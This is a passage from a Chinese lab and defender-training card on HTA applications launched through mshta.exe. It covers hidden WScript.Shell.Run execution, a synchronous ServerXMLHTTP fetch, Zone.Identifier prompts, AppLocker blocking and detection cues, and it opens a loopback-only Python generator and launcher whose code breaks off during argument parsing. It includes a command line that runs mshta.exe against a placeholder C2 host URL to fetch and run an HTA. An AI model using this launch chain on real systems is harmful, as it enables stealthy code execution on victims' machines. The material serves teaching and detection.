# HTA 应用启动链（R-C2X-175）

语言/运行时：Windows 脚本宿主 HTA（HTML + JScript/VBScript，经 `mshta.exe` 运行）；随附 Python 3.11+ 单文件生成、校验与回环自检程序 ｜ 平台与架构：Windows 10/11 x64（`mshta.exe` 随系统存在，已标记弃用） ｜ 依赖与版本：`mshta.exe`（Windows 10 1809+ / Windows 11 自带，无独立版本号）、`Msxml2.ServerXMLHTTP.6.0`（Windows 内置 MSXML 6.0）、Python 3.11+（仅标准库） ｜ 前提与权限：无需管理员；仅已授权隔离靶场或本机回环；使用自编 HTA 模板与自建测试文件，回环服务只绑定回环或私网地址；`--launch` 与 `--mark-zone` 需 Windows ｜ 动作：按配置生成自编 HTA（JScript `WScript.Shell.Run`、JScript `Msxml2.ServerXMLHTTP.6.0` 同步拉取、VBScript `CreateObject("WScript.Shell").Run`）→ 校验 `HTA:APPLICATION` 属性与调用特征 → 检查或写入 `Zone.Identifier` → 构造 `mshta.exe <HTA_FILE>` 或 `mshta.exe "http://<C2_HOST>:<LOCAL_PORT>/<FILE>.hta"` → 可选启动回环 HTTP 服务与 `mshta.exe`，映射策略拦截、安全提示与超时失败分支 ｜ 占位符：`<APP_NAME>`、`<HTA_FILE>`、`<PAYLOAD_URL>`、`<COMMAND>`、`<C2_HOST>`、`<LISTEN_HOST>`、`<LOCAL_PORT>`、`<CONFIG_FILE>`、`<LOG_LEVEL>` ｜ 证据状态：文档核对

## 用途与边界

本卡对应交接需求 R-C2X-175，面向防守方学习与隔离靶场教学，说明 HTA（HTML Application）经 `mshta.exe` 启动的内联脚本与同步拉取两条调用链，以及由此产生的进程链、网络、脚本引擎与内存观测面。HTA 使用与 Internet Explorer 相同的模型和技术，但在浏览器之外以受信任的完整应用运行，可访问本机文件、注册表与 COM 对象；`mshta.exe` 是受信任的微软签名二进制，可执行本地 `.hta` 文件或直接从 URL 取回 HTA（ATT&CK T1218.005，[机制与源码拆解](../../../../安全开发/公开漏洞分析/初始访问与多阶段利用/投递格式与恶意附件/机制与源码拆解.md) 第 3.2 节、[检测映射](../../../../安全开发/公开漏洞分析/初始访问与多阶段利用/投递格式与恶意附件/检测映射.md) 第 2 节与附录 B）。

本卡附带单文件 `hta_launch_check.py`：只用 Python 3.11+ 标准库，按四层配置注入生成三种自编 HTA 模板（JScript `WScript.Shell.Run` 隐藏启动、JScript `Msxml2.ServerXMLHTTP.6.0` 同步 GET 后启动、VBScript `CreateObject("WScript.Shell").Run`），解析并校验 `HTA:APPLICATION` 属性、`Run(..., 0, false)`、同步 `open/send`、`window.close` 与本地 URL；读取或写入 NTFS 备用数据流 `Zone.Identifier` 并判定安全提示；构造 `mshta.exe` 本地文件或 URL 命令行；可在 `127.0.0.1` 启动测试 HTTP 服务、启动 `mshta.exe`（仅 Windows），并把 WinError 1260（策略拦截）与超时映射为 D02 退出码。`--selftest` 只在内存中生成与校验，不写文件、不监听端口、不启动 `mshta.exe`。

**边界**：全部示例只使用 `127.0.0.1`、私网地址、`.test` 本地域名、占位符路径与自编测试命令；不写真实域名、公网 IP、凭据、令牌、密钥与外部服务地址；不包含可执行恶意载荷或真实下载地址。`--write`、`--serve`、`--launch`、`--mark-zone` 只允许在已授权隔离靶场对自建文件使用，并按文末「清理与回滚」删除产物。配置、日志、退出码、分段与注释按 [公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）、[数据契约](../../../../../项目文档/数据契约.md)「代码卡」与 [写作规范](../../../../../项目文档/写作规范.md)。证据状态：**文档核对**——机制描述来自库内投递格式专题与微软公开 API 文档；程序仅做静态编写与语法核对，未在 Windows 实机运行 `mshta.exe`，未采集 Sysmon/AMSI/AppLocker 事件。

### 调用链关键约定与易错点

1. **HTA 与 `mshta.exe` 运行模型**。`.hta` 由 `mshta.exe` 解释，页面位于 `<head>` 的 `<HTA:APPLICATION>` 控制窗口与实例属性：本卡模板设 `ID="app"`、`APPLICATIONNAME="<APP_NAME>"`、`SHOWINTASKBAR="no"`、`WINDOWSTATE="minimize"`、`SINGLEINSTANCE="yes"`，配合隐藏窗口启动子进程，使交互窗口最小化且不占任务栏。属性名与值大小写不敏感，mshta 缺少这些属性仍可运行；因此检测不能只匹配 `WINDOWSTATE` 或 `SHOWINTASKBAR`，应结合脚本调用与子进程判断。

2. **JScript 隐藏启动链**。`new ActiveXObject("WScript.Shell")` 通过 COM 创建 `WScript.Shell` 对象；`shell.Run("<COMMAND>", 0, false)` 的第一个参数是完整命令行，第二个参数 `0` 为 `SW_HIDE`（隐藏子进程窗口），第三个参数 `false` 表示不等待子进程结束。随后 `window.close()` 关闭 HTA 窗口，`mshta.exe` 随之退出，而子进程留在系统中继续运行，父进程 PID 失效但进程审计仍记录父映像 `mshta.exe`。易错点：`<COMMAND>` 含反斜杠或双引号时必须在 JScript 字符串内转义为 `\\`、`\"`，否则命令被改写或脚本语法错误；`Run` 返回 0 只表示创建发起结果，不代表子进程成功。

3. **JScript 同步拉取链**。`new ActiveXObject("Msxml2.ServerXMLHTTP.6.0")` 创建 MSXML 6.0 服务端 HTTP 对象；`setTimeouts(5000, 5000, 5000, 10000)` 依次设置解析、连接、发送、接收四个阶段的毫秒超时；`open("GET", "<PAYLOAD_URL>", false)` 第三参数 `false` 表示同步，`send()` 阻塞到响应到达或超时；读取 `status === 200` 与 `responseText` 后再 `Run` 或直接 `window.close()`。`Msxml2.ServerXMLHTTP.6.0` 不受浏览器同源策略约束，适合脚本宿主直接访问 URL；同步期间窗口不响应，省略 `setTimeouts` 时默认超时可能长达数分钟，体现为进程长时间挂起而非失败。HTTPS 证书校验由系统 Schannel/受信任根决定，自签靶场需导入测试根证书，不在模板里绕过校验。

4. **VBScript 变体**。`CreateObject("WScript.Shell").Run "<COMMAND>", 0, False` 与 JScript 等效；VBScript 字符串内双引号用 `""` 转义，`window.close` 作为无括号的方法调用，`False` 不区分大小写但必须写全。`On Error Resume Next` 让对象创建或 `Run` 失败时不中断脚本，直接执行 `window.close`，因此失败时既无弹窗也无日志，只能从父进程退出与后续子进程缺失判断。

5. **启动方式与命令行特征**。本地文件 `mshta.exe <HTA_FILE>`，远程 `mshta.exe "http://<C2_HOST>:<LOCAL_PORT>/<FILE>.hta"`（需求行的 `<HOST>` 对应 D02 `<C2_HOST>`，`<FILE>.hta` 取 `<HTA_FILE>` 的文件名；本卡默认回环 `127.0.0.1:8080`）。ATT&CK 还列出 `javascript:`、`vbscript:` 内联脚本形式，本卡不生成该形态。`mshta.exe` 命令行同时含进程名与 `http://`、`.hta`、临时目录或下载目录，是 Sysmon 1 与 4688 的首要线索；URL 方式下 `mshta.exe` 自身发起 HTTP 请求（Sysmon 3/22、代理日志），下载的 HTA 在内存或临时区解析，不一定在磁盘留下 `.hta` 文件。

6. **`Zone.Identifier` 与安全提示**。从浏览器、邮件或即时通信下载的本地 HTA 会带 NTFS 备用数据流 `:Zone.Identifier`，内容为 `[ZoneTransfer]` 段的 `ZoneId` 与 `HostUrl`；`ZoneId=3` 表示 Internet，`ZoneId=2` 为 Intranet，`0/1` 为本地，`4` 为受限站点。附件管理器看到 `ZoneId` 3/4 会附加 Mark-of-the-Web 并触发安全提示（"Open File - Security Warning" 或 SmartScreen 提示），无人值守启动会停在对话框直到超时；本卡程序在 `--launch` 前读取该流并在预期提示时记 WARN `zone.prompt_expected`。URL 直接启动由 `mshta.exe` 自行取回，不存在本地 `Zone.Identifier` 流，但仍受代理、网络区与 URL 策略限制。`Zone.Identifier` 仅 NTFS 支持，FAT/exFAT/网络共享与部分非 Windows 文件系统不保留该流。

7. **组策略、SRP 与 AppLocker 拦截**。软件限制策略（SRP）、AppLocker 可执行规则或 WDAC 拒绝 `mshta.exe` 时，`CreateProcess` 以 `ERROR_ACCESS_DISABLED_BY_POLICY`（Win32 错误 1260，界面提示被组策略阻止）失败；AppLocker 在 `Microsoft-Windows-AppLocker/EXE and DLL` 记录事件 8004（被规则拒绝）与 8002（被规则允许），并带规则名与文件路径。本卡程序把 WinError 1260 映射为退出码 4、短码 `E_PERM` 并记 `launch.blocked`；错误 2 映射 `E_NOT_FOUND`（退出 1），错误 5 映射 `E_PERM`（退出 4）。策略名与规则 GUID 随环境不同，写卡时未在域控或目标机核对，检测以事件 8004 字段与命令行关联为准。

8. **检测与误报**。合法 HTA 管理页面、内网工具与部分安装程序也会调用 `mshta.exe`，不能只按进程名封禁。组合条件更可行：`mshta.exe` 命令行含 `http(s)://`、`.hta`、临时/下载目录、`javascript:`/`vbscript:`，父进程为文档宿主、浏览器或邮件客户端，随后出现 `powershell`/`cmd`/`wscript` 子进程，或在 `mshta.exe` 进程树里出现 `Msxml2.ServerXMLHTTP` 访问。AMSI 是否扫描 `mshta` 内的 JScript/VBScript 取决于版本与路径（库内检测映射标为预期推理），AMSI 命中不等于执行成功；`HTA:APPLICATION` 与 `mshta` 内存特征属于静态或内存扫描线索，需与进程、网络和时间线互证。

9. **本卡程序约定**。所有占位符按「命令行 > `CSKF_*` 环境变量 > JSON 字段 > 默认值」四层合并，空字符串视为未设置；`--selftest` 与 `--help` 不产生文件与网络副作用；`--write` 拒绝覆盖已有文件，除非加 `--force`；`--mark-zone` 必须与 `--write` 同时使用且仅支持 Windows NTFS；`--serve` 只监听 `<LISTEN_HOST>`（回环或私网）的 `<LOCAL_PORT>`；`--launch` 只在 Windows 调用 `mshta.exe`，非 Windows 退出 1（`E_ARG`）。

## 配置、占位符与日志

只列本卡用到的占位符：D02 已有的 `<C2_HOST>`、`<LISTEN_HOST>`、`<LOCAL_PORT>`、`<CONFIG_FILE>`、`<LOG_LEVEL>`，以及按需求行与 D02 命名规则在卡内新增的 `<APP_NAME>`、`<HTA_FILE>`、`<PAYLOAD_URL>`、`<COMMAND>`（跨卡复用前应先登记到 D02 第 2 节并同步 D18 术语表）。需求行中的 `<HOST>` 在本卡统一写作 `<C2_HOST>`；`<FILE>.hta` 取 `<HTA_FILE>` 的文件名。

| 占位符 | 类型与默认值 | JSON 字段 | 环境变量 | 编译期宏 | 命令行 | 本卡用途与约束 |
| --- | --- | --- | --- | --- | --- | --- |
| `<APP_NAME>`（本卡新增） | string，默认 `CSKF-Lab-App`；`^[A-Za-z0-9._-]{1,64}$` | `app_name` | `CSKF_APP_NAME` | `CSKF_APP_NAME_DEFAULT` | `--app-name` | 写入 `HTA:APPLICATION` 的 `APPLICATIONNAME`；校验时要求与生成值一致 |
| `<HTA_FILE>`（本卡新增） | path，默认 `./out/app.hta`；长度 1–260、以 `.hta` 结尾、不含空字节 | `hta_file` | `CSKF_HTA_FILE` | `CSKF_HTA_FILE_DEFAULT` | `--hta-file` | `--write` 输出文件、`--launch` 本地目标；文件名组成回环服务路由与 URL `<FILE>.hta` |
| `<PAYLOAD_URL>`（本卡新增） | url，默认 `http://127.0.0.1:8080/payload.txt`；绝对 `http://`/`https://`，长度 ≤512，仅回环/私网 IP、`localhost` 或 `.test`，无 `user:pass@` 与空白 | `payload_url` | `CSKF_PAYLOAD_URL` | `CSKF_PAYLOAD_URL_DEFAULT` | `--payload-url` | fetch 变体 `http.open("GET", "<PAYLOAD_URL>", false)` 的同步拉取地址 |
| `<COMMAND>`（本卡新增） | string，默认 `cmd.exe /c echo cskf-lab-marker>%TEMP%\cskf-hta-marker.txt`；1–512 字符单行，不含 `<` 与 `</script` | `command` | `CSKF_COMMAND` | `CSKF_COMMAND_DEFAULT` | `--command` | `WScript.Shell.Run` 启动命令；只写自编测试命令，生成时按 JScript/VBScript 规则转义 |
| `<C2_HOST>`（D02 2.2） | host，默认 `127.0.0.1`；回环/私网 IP、`localhost` 或 `.test`，不含端口与路径 | `c2_host` | `CSKF_C2_HOST` | `CSKF_C2_HOST_DEFAULT` | `--c2-host` | URL 启动方式的主机部分 `http://<C2_HOST>:<LOCAL_PORT>/<FILE>.hta` |
| `<LISTEN_HOST>`（D02 2.6） | host，默认 `127.0.0.1`；回环/私网 IP、`localhost` 或 `.test` | `listen_host` | `CSKF_LISTEN_HOST` | `CSKF_LISTEN_HOST_DEFAULT` | `--listen-host` | 回环测试 HTTP 服务绑定地址；拒绝通配地址与非本地地址 |
| `<LOCAL_PORT>`（D02 2.6） | uint16，默认 `8080`；1–65535 | `local_port` | `CSKF_LOCAL_PORT` | `CSKF_LOCAL_PORT_DEFAULT` | `--local-port` | 回环服务端口，同时用于构造 `<PAYLOAD_URL>` 默认值与启动 URL |
| `<CONFIG_FILE>`（D02 2.4） | path，默认 `./cskf.json`；`--config` > `CSKF_CONFIG` > 默认；显式指定不存在退出 1 | —（入口，不在 JSON 内） | `CSKF_CONFIG` | `CSKF_CONFIG_DEFAULT` | `--config` | 可选 JSON 配置；≤1 MiB、UTF-8 无 BOM、顶层对象、拒绝重复键与 `NaN`/`Infinity`；未知字段只记字段名 |
| `<LOG_LEVEL>`（D02 2.4） | enum，默认 `INFO`；`DEBUG`/`INFO`/`WARN`/`ERROR` | `log_level` | `CSKF_LOG_LEVEL` | `CSKF_LOG_LEVEL_DEFAULT` | `--log-level` | `stderr` JSON Lines 过滤阈值，低于该级别不写 |

程序自有开关：`--help`（打印用法退出 0）、`--selftest`（默认动作，离线内存自检）、`--write`（生成并写入 `<HTA_FILE>`）、`--mark-zone 1..4`（配合 `--write` 写入测试 `Zone.Identifier`，仅 Windows）、`--serve`（启动回环测试服务）、`--launch`（启动 `mshta.exe`，仅 Windows）、`--target local|url`（启动形态，默认 `local`）、`--max-requests 0..100`（默认 2，回环服务收到该数量请求后停止；0 表示持续运行到 Ctrl+C）、`--timeout 1..300`（默认 30 秒，用于服务等待与 `mshta.exe` 等待）、`--force`（允许覆盖已存在的 `<HTA_FILE>`）。错误分类：未知/缺值参数、格式不符、越界、`log_level` 非枚举、显式配置不存在退出 1（`E_ARG`）；JSON 语法错误、BOM、非 UTF-8、重复键、`NaN`/`Infinity`、顶层非对象、空文件、超 1 MiB、字段类型不符及环境数字解析失败退出 3（`E_JSON`/`E_VERIFY`）；配置读取权限被拒和回环端口绑定失败退出 4（`E_PERM`）；`mshta.exe` 缺失退出 1（`E_NOT_FOUND`）；等待超时退出 2（`E_TIMEOUT`）。

隔离靶场 `cskf.json` 示例（字段只含本卡用到项，合法 JSON，可用 `jq -e . cskf.json` 校验；不含真实令牌、凭据、外部主机与真实命令）：

```json
{
  "app_name": "CSKF-Lab-App",
  "hta_file": "./out/app.hta",
  "payload_url": "http://127.0.0.1:8080/payload.txt",
  "command": "cmd.exe /c echo cskf-lab-marker>%TEMP%\\cskf-hta-marker.txt",
  "c2_host": "127.0.0.1",
  "listen_host": "127.0.0.1",
  "local_port": 8080,
  "variant": "run",
  "log_level": "INFO"
}
```

条件：仅在隔离靶场临时目录使用，测试后连同生成的 `.hta` 一起删除，不提交入库；`local_port` 在 JSON 中必须是整数（布尔或字符串按 `E_VERIFY` 拒绝），环境变量与命令行按十进制解析；默认 `./cskf.json` 不存在时跳过 JSON 层并记 WARN，显式指定缺失退出 1。JSON 块按 RFC 8259 不支持注释与尾随逗号。
检测/噪声：读取配置只访问该单个文件，不产生网络连接或进程；`config.loaded` 只记主机、文件路径、变体、URL、日志级别与命令长度（`command_len`），不输出配置文件原文；未知字段只记字段名不记值。

`stderr` 日志按 D02 第 4 节输出 JSON Lines，不新增固定字段：固定字段 `ts`（RFC 3339 UTC 毫秒带 `Z`）、`level`、`component`（固定 `htacheck`）、`event`、`session_id`（空串）、`task_id`（空串）、`rc`（0–4）、`msg`（单行 ≤256 字符）；可选 `err`、`remote_addr`、`bytes`、`duration_ms`。事件名：`config.loaded`、`config.unknown_field`（WARN）、`config.default_missing`（WARN）、`hta.written`、`zone.inspect`、`zone.written`、`zone.prompt_expected`（WARN）、`launch.cmd`、`launch.exit`、`launch.blocked`、`launch.failed`、`launch.timeout`、`server.listen`、`http.request`、`http.peer_closed`（DEBUG）、`server.timeout`、`server.stop`、`selftest.begin`、`selftest.variant`（DEBUG）、`selfcheck.ok`、`interrupted`、`fatal`。这些是**本程序自产日志**，不是 Windows 事件日志或 Sysmon 记录。

一条虚构的成功流程日志示例（时间戳、字节数与端口均为示意值，不是实测输出）：

```jsonl
{"ts":"2026-12-23T08:00:00.100Z","level":"INFO","component":"htacheck","event":"config.loaded","session_id":"","task_id":"","rc":0,"msg":"config loaded: app=CSKF-Lab-App hta_file=./out/app.hta variant=fetch payload_url=http://127.0.0.1:8080/payload.txt c2_host=127.0.0.1 listen_host=127.0.0.1 local_port=8080 log_level=INFO command_len=58 json_loaded=true"}
{"ts":"2026-12-23T08:00:00.110Z","level":"INFO","component":"htacheck","event":"selfcheck.ok","session_id":"","task_id":"","rc":0,"msg":"offline hta self-check passed (no network, no mshta)"}
{"ts":"2026-12-23T08:00:01.200Z","level":"INFO","component":"htacheck","event":"hta.written","session_id":"","task_id":"","rc":0,"msg":"hta written: variant=fetch app=CSKF-Lab-App bytes=1180"}
{"ts":"2026-12-23T08:00:02.000Z","level":"INFO","component":"htacheck","event":"server.listen","session_id":"","task_id":"","rc":0,"msg":"loopback server listening on http://127.0.0.1:8080 routes=/app.hta,/payload.txt"}
{"ts":"2026-12-23T08:00:02.400Z","level":"INFO","component":"htacheck","event":"http.request","session_id":"","task_id":"","rc":0,"msg":"GET /app.hta status=200 ua=mshta/11.0","remote_addr":"127.0.0.1:51500","bytes":1180}
{"ts":"2026-12-23T08:00:02.450Z","level":"INFO","component":"htacheck","event":"launch.cmd","session_id":"","task_id":"","rc":0,"msg":"mshta command: mshta.exe \"http://127.0.0.1:8080/app.hta\""}
```

条件：仅在已授权隔离靶场运行程序时查看；`stderr` 重定向到仅当前用户可读写的受控文件，用完删除，不提交入库；每行一个完整 JSON 对象，可用 `jq -c .` 校验；`--log-level DEBUG` 才会出现 `selftest.variant` 与 `http.peer_closed`。
检测/噪声：日志为本程序自产记录，不是系统遥测；`msg` 不含配置原文、响应正文与任何凭据，`remote_addr` 只写 `IP:端口`，请求路径不记录查询串。

| 退出码 | 短码 | 触发场景（本卡程序实际返回） |
| --- | --- | --- |
| 0 | `E_OK` | `--help`；`--selftest` 全部通过并输出 `self-check ok`；`--write`/`--serve`/`--launch` 全部完成；Ctrl+C 中断持续服务 |
| 1 | `E_ARG` / `E_NOT_FOUND` | 未知参数、缺值、`log_level`/`variant` 非法、主机或 URL 非回环/私网、`hta_file` 不以 `.hta` 结尾、命令含 `<` 或 `</script`、端口越界、`--mark-zone` 未配合 `--write` 或在非 Windows 使用、`--launch` 在非 Windows 使用、`--write` 目标已存在未加 `--force`、`mshta.exe` 不存在（`E_NOT_FOUND`） |
| 2 | `E_TIMEOUT` / `E_INTERNAL` | `mshta.exe` 等待超过 `--timeout`（`E_TIMEOUT`）；回环服务未在超时内收到 `--max-requests` 个请求（`E_TIMEOUT`）；`mshta.exe` 非 0 退出、文件写入异常、未预期异常（`E_INTERNAL`） |
| 3 | `E_JSON` / `E_VERIFY` | 配置 JSON 语法错误、BOM、非 UTF-8、重复键、`NaN`/`Infinity`、顶层非对象、空文件或超 1 MiB（`E_JSON`）；JSON 字段类型不符、环境变量数字解析失败、生成的 HTA 未通过结构与调用特征校验（`E_VERIFY`） |
| 4 | `E_PERM` | 配置读取被拒、回环端口绑定失败或占用、写入 HTA / `Zone.Identifier` 被拒；`mshta.exe` 被 AppLocker/SRP 策略拦截（WinError 1260）或访问被拒（WinError 5） |

构建：无编译步骤（Python 3.11+ 仅标准库；保存为 `hta_launch_check.py` 后可用 `python -m py_compile hta_launch_check.py` 做语法检查，`__pycache__` 用后删除）；实际 `--launch`/`--mark-zone` 验证需 Windows 10/11 x64 自带的 `mshta.exe` 与 NTFS 卷，不产生需提交的二进制产物。

校验：`python hta_launch_check.py --selftest`（离线内存自检，不写文件、不监听端口、不启动 `mshta.exe`；期望 `stdout` 最后一行 `self-check ok: ...`、退出码 0；`stderr` 为 D02 JSON Lines，可用 `2>verify.jsonl` 后 `jq -c . verify.jsonl` 校验；非法参数/配置退出 1、3 或 4；本卡未在 Windows 实机运行 `mshta.exe`）。

## 代码单元

源码按职责分为 12 段，下方每段依次给出解析、代码块与紧邻的 `条件：`、`检测/噪声：` 两行；各段按源码顺序拼合（去掉各块首行 `# hta_launch_check.py 第 n/12 段` 注释）即得可由 `构建：`/`校验：` 命令处理的单文件程序 `hta_launch_check.py`。第 1–3 段为 D02 日志、命令行与 JSON 配置加载，第 4–5 段为配置合并与字段校验，第 6–7 段为 HTA 模板生成与静态校验，第 8 段为 `Zone.Identifier`，第 9 段为 `mshta.exe` 启动与失败映射，第 10 段为回环测试服务，第 11 段为离线自检，第 12 段为动作编排与入口 `main`。注释按 [写作规范](../../../../../项目文档/写作规范.md)「详尽注释」与 D02 第 7.1 节补写。

### 1. 文件头、常量、受控错误与 JSON Lines 日志

本段给出 `hta_launch_check.py` 的用途、标准库导入、D02 退出码、大小上限、隔离靶场默认值、字段与 HTA 解析正则、`CheckError` 类与 `emit_log`。`emit_log` 输出固定字段 JSON Lines 到 `stderr`，低于当前阈值丢弃，`msg`/`err` 截断到 256 字符，写失败不影响退出码；日志不打印配置原文与响应正文。

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# hta_launch_check.py 第 1/12 段：文件头、常量、受控错误与 JSON Lines 日志
"""HTA 应用启动链离线教学与回环自检程序（Python 3.11+，仅标准库）。

在已授权隔离靶场中完成：生成自编 HTA 模板（JScript 隐藏启动、JScript 同步拉取、
VBScript）；解析校验 HTA:APPLICATION 与脚本调用；检查或写入 Zone.Identifier；
构造 mshta.exe 本地/URL 启动命令，并可选启动回环 HTTP 测试服务与 mshta.exe。
所有示例只用 127.0.0.1、私网地址、临时文件与自编文本，不含真实域名、公网 IP、
凭据、令牌、密钥或外部服务地址。配置、日志与退出码按 R-C2X-D02 公共约定。
"""
from __future__ import annotations

import datetime
import errno
import html
import http.server
import ipaddress
import json
import os
import pathlib
import re
import shutil
import socket
import subprocess
import sys
import threading
import time
import urllib.parse
from dataclasses import dataclass, field, replace
from typing import Any, Callable

# D02 第 5.1 节退出码：0 成功、1 参数错误、2 网络/超时/内部错误、3 校验失败、4 权限不足。
EXIT_OK = 0
EXIT_ARG = 1
EXIT_INTERNAL = 2
EXIT_VERIFY = 3
EXIT_PERM = 4

# D02 第 4.1 节日志级别；低于阈值的日志不写 stderr。
LOG_LEVELS = {"DEBUG": 0, "INFO": 1, "WARN": 2, "ERROR": 3}
_LOG_STATE = {"threshold": 1}

# 大小上限：配置 1 MiB（D02）、自编 HTA 256 KiB、回环标记载荷 4 KiB。
MAX_CONFIG_BYTES = 1048576
MAX_HTA_BYTES = 262144
MAX_PAYLOAD_BYTES = 4096

# 隔离靶场默认值；语义等同 D02 编译期默认宏，不得换成公网地址或真实文件路径。
DEFAULT_CONFIG_PATH = "./cskf.json"
DEFAULT_APP_NAME = "CSKF-Lab-App"
DEFAULT_HTA_FILE = "./out/app.hta"
DEFAULT_C2_HOST = "127.0.0.1"
DEFAULT_LISTEN_HOST = "127.0.0.1"
DEFAULT_LOCAL_PORT = 8080
DEFAULT_VARIANT = "run"
DEFAULT_LOG_LEVEL = "INFO"
DEFAULT_COMMAND = "cmd.exe /c echo cskf-lab-marker>%TEMP%\\cskf-hta-marker.txt"
DEFAULT_PAYLOAD_URL = "http://127.0.0.1:8080/payload.txt"

# 字段格式与 HTA 解析正则；标签/属性不区分大小写，脚本正文用 DOTALL 捕获。
APP_NAME_RE = re.compile(r"^[A-Za-z0-9._-]{1,64}$")
HOST_RE = re.compile(r"^[A-Za-z0-9.-]{1,253}$")
DIGITS_RE = re.compile(r"^[0-9]{1,6}$")
HTA_TAG_RE = re.compile(r"<HTA:APPLICATION\b([^>]*?)/?>", re.IGNORECASE | re.DOTALL)
ATTR_RE = re.compile(r'([A-Za-z_][A-Za-z0-9_]*)\s*=\s*"([^"]*)"')
SCRIPT_RE = re.compile(
    r'<script\b[^>]*?\blanguage\s*=\s*"([^"]+)"[^>]*>(.*?)</script>',
    re.IGNORECASE | re.DOTALL)
URL_RE = re.compile(r'https?://[^\s"\'<>]+', re.IGNORECASE)
PLACEHOLDER_RE = re.compile(r"<[A-Z][A-Z0-9_]{1,31}>")
KNOWN_CONFIG_FIELDS = {
    "app_name", "hta_file", "payload_url", "command", "c2_host",
    "listen_host", "local_port", "variant", "log_level",
}

class CheckError(Exception):
    """受控错误：携带 D02 退出码、E_* 短码与原因，由 main 统一记 fatal。"""

    def __init__(self, code: int, short: str, detail: str) -> None:
        super().__init__(detail)
        # 退出码与短码分字段保存，便于日志与退出码各取所需
        self.code = code
        self.short = short
        self.detail = detail

def _json_escape(value: str) -> str:
    """把单行文本转成 JSON 字符串内容，不转义非 ASCII 字符。"""
    return json.dumps(value, ensure_ascii=False)[1:-1]

def emit_log(level: str, event: str, rc: int, msg: str, *,
             err: str | None = None, remote_addr: str | None = None,
             bytes_count: int | None = None,
             duration_ms: int | None = None) -> None:
    """按 D02 第 4 节向 stderr 写一条 JSON Lines；低于阈值或写失败不改退出码。

    component 固定为 htacheck，session_id/task_id 固定空串；可选字段仅在提供时输出。
    """
    if LOG_LEVELS.get(level, 3) < _LOG_STATE["threshold"]:
        # 低于当前级别的日志直接丢弃，避免调试细节淹没失败记录
        return
    now = datetime.datetime.now(datetime.timezone.utc)
    # RFC 3339 UTC 毫秒时间戳，固定带 Z 后缀，不使用本地时区
    ts = now.strftime("%Y-%m-%dT%H:%M:%S.") + f"{now.microsecond // 1000:03d}Z"
    line = (
        '{"ts":"' + ts + '","level":"' + level + '","component":"htacheck",'
        '"event":"' + _json_escape(event) + '","session_id":"","task_id":"",'
        '"rc":' + str(rc) + ',"msg":"' + _json_escape(msg[:256]) + '"'
    )
    # 可选字段按需追加，err 同样截断到 256 字符，不写 null 占位
    if err is not None:
        line += ',"err":"' + _json_escape(err[:256]) + '"'
    if remote_addr is not None:
        line += ',"remote_addr":"' + _json_escape(remote_addr[:64]) + '"'
    if bytes_count is not None:
        line += ',"bytes":' + str(int(bytes_count))
    if duration_ms is not None:
        line += ',"duration_ms":' + str(int(duration_ms))
    # 写 stderr；重定向或管道关闭导致失败时忽略，不影响业务退出码
    try:
        sys.stderr.write(line + "}\n")
        sys.stderr.flush()
    except Exception:
        pass
```

条件：见卡头前提；本段另需 Python 3.11+ 标准库与可写 `stderr`（不支持时写失败被忽略）；所有默认值仅用于隔离靶场。
检测/噪声：本段只有常量、异常类与日志函数，无文件、网络或进程行为；`emit_log` 产生 `stderr` JSON Lines（程序自产记录，非系统遥测），不写配置原文、HTA 正文或子进程输出。

### 2. 用法文本与命令行解析

本段实现 `USAGE` 文本、`CliOptions`、`CLI_VALUE_FLAGS`、`_need_value` 与 `parse_args`：`parse_args` 扫描 argv，识别 `--help`、五个布尔开关（`--selftest`/`--write`/`--serve`/`--launch`/`--force`）、`--config`、`--target`、`--mark-zone`（1–4）、`--max-requests`（0–100）、`--timeout`（1–300）与 9 个字符串字段覆盖选项；`--help` 立即返回不校验后续参数，未知参数、缺值、空值与越界按 `E_ARG(1)` 拒绝。

```python
# hta_launch_check.py 第 2/12 段：用法文本与命令行解析
USAGE = """用法（仅限已授权隔离靶场）：
  python hta_launch_check.py --selftest
  python hta_launch_check.py --write [--variant run|fetch|vbscript] [--force]
  python hta_launch_check.py --write --mark-zone 3
  python hta_launch_check.py --serve --variant fetch --max-requests 2 --timeout 30
  python hta_launch_check.py --serve --launch --target url --variant fetch
  python hta_launch_check.py --launch --target local --timeout 20
覆盖顺序：命令行 > CSKF_* 环境变量 > JSON 字段 > 默认值。
--launch 与 --mark-zone 仅支持 Windows；--mark-zone 需与 --write 同时使用。
"""

@dataclass
class CliOptions:
    """命令行解析结果：动作开关、覆盖值、服务参数与交互标记。"""

    config_path: str = ""
    explicit_config: bool = False
    selftest: bool = False
    write: bool = False
    serve: bool = False
    launch: bool = False
    force: bool = False
    help: bool = False
    target: str = "local"
    mark_zone: int = -1
    max_requests: int = 2
    timeout_seconds: int = 30
    values: dict[str, str] = field(default_factory=dict)

# 字符串字段的命令行开关与 JSON 字段名一一对应；local_port 单独做整数校验。
CLI_VALUE_FLAGS = {
    "--app-name": "app_name",
    "--hta-file": "hta_file",
    "--payload-url": "payload_url",
    "--command": "command",
    "--c2-host": "c2_host",
    "--listen-host": "listen_host",
    "--local-port": "local_port",
    "--variant": "variant",
    "--log-level": "log_level",
}

def _need_value(argv: list[str], index: int, flag: str) -> str:
    """取开关后的非空值；缺值或空串按 E_ARG(1) 拒绝。"""
    if index + 1 >= len(argv) or argv[index + 1] == "":
        raise CheckError(EXIT_ARG, "E_ARG", f"{flag} 需要非空值")
    return argv[index + 1]

def parse_args(argv: list[str]) -> CliOptions:
    """扫描 argv：识别动作开关、--help、--config 与全部覆盖选项。"""
    opts = CliOptions()
    index = 0
    while index < len(argv):
        arg = argv[index]
        # --help 立即返回，不继续校验后续参数也不接触配置
        if arg == "--help":
            opts.help = True
            return opts
        # 五个布尔开关直接写入同名属性（--force 等）
        if arg in ("--selftest", "--write", "--serve", "--launch", "--force"):
            setattr(opts, arg[2:].replace("-", "_"), True)
            index += 1
            continue
        # --config 记录路径并标记显式指定，缺失时不能静默回退默认
        if arg == "--config":
            opts.config_path = _need_value(argv, index, arg)
            opts.explicit_config = True
            index += 2
            continue
        if arg == "--target":
            value = _need_value(argv, index, arg)
            if value not in ("local", "url"):
                raise CheckError(EXIT_ARG, "E_ARG", "--target 只能是 local 或 url")
            opts.target = value
            index += 2
            continue
        if arg == "--mark-zone":
            value = _need_value(argv, index, arg)
            # ZoneId 只允许 1–4，避免写入无意义或越界区号
            if not DIGITS_RE.fullmatch(value) or not 1 <= int(value) <= 4:
                raise CheckError(EXIT_ARG, "E_ARG", "--mark-zone 需为 1–4")
            opts.mark_zone = int(value)
            index += 2
            continue
        if arg == "--max-requests":
